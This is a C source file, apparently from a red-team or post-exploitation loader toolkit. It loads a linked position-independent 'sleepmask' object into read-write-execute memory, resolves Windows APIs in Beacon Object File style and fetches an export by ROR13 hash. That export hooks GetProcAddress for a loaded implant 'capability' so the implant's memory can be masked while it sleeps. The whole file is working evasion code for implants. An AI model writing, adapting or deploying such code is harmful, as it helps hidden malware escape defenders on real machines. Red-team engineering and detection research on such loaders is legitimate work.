#include <windows.h>
#include "../compost.h"
#include "../tcg.h"

WINBASEAPI HMODULE WINAPI KERNEL32$LoadLibraryA(LPCSTR lpLibFileName);
WINBASEAPI LPVOID WINAPI KERNEL32$GetProcAddress(HMODULE hModule, LPCSTR lpProcName);

typedef void (*SLEEPMASK_PICO)(char *capability, size_t size);

DWORD __ror13_sleepmask();

char __PICODATA__[0] __attribute__((section("sleep_pico")));

char * find_sleep_pico() {
    return (char *)&__PICODATA__;
}

void *get_sleep_hook(char *capability, size_t size) {
	// Uses LibTCG to load a linked PICO, which is used to hook GetProcAddress for the loaded capability. The sleepmask PICO is not obfuscated.

	char *pico = find_sleep_pico();

	// Resolve necessary WIN32 APIs.
	IMPORTFUNCS funcs;
	funcs.LoadLibraryA = (__typeof__(LoadLibraryA) *) KERNEL32$LoadLibraryA;
	funcs.GetProcAddress = (__typeof__(GetProcAddress) *) KERNEL32$GetProcAddress;

	// Allocate memory.
	char *pico_data = alloc_rw(NULL, PicoDataSize(pico));
	char *pico_code = alloc_rwx(NULL, PicoCodeSize(pico));

	// Load the sleepmask PICO.
	PicoLoad(&funcs, pico, pico_code, pico_data);

	// Set up the sleepmask PICO to provide it with the address and size of the capability.
	SLEEPMASK_PICO entrypoint = (SLEEPMASK_PICO) PicoEntryPoint(pico, pico_code);
	entrypoint(capability, size);

	// Retrieve a pointer to the sleepmask() function from the loaded PICO.
	void *sleep_hook = (void *) PicoGetExport(pico, pico_code, __ror13_sleepmask());

	return sleep_hook;
}
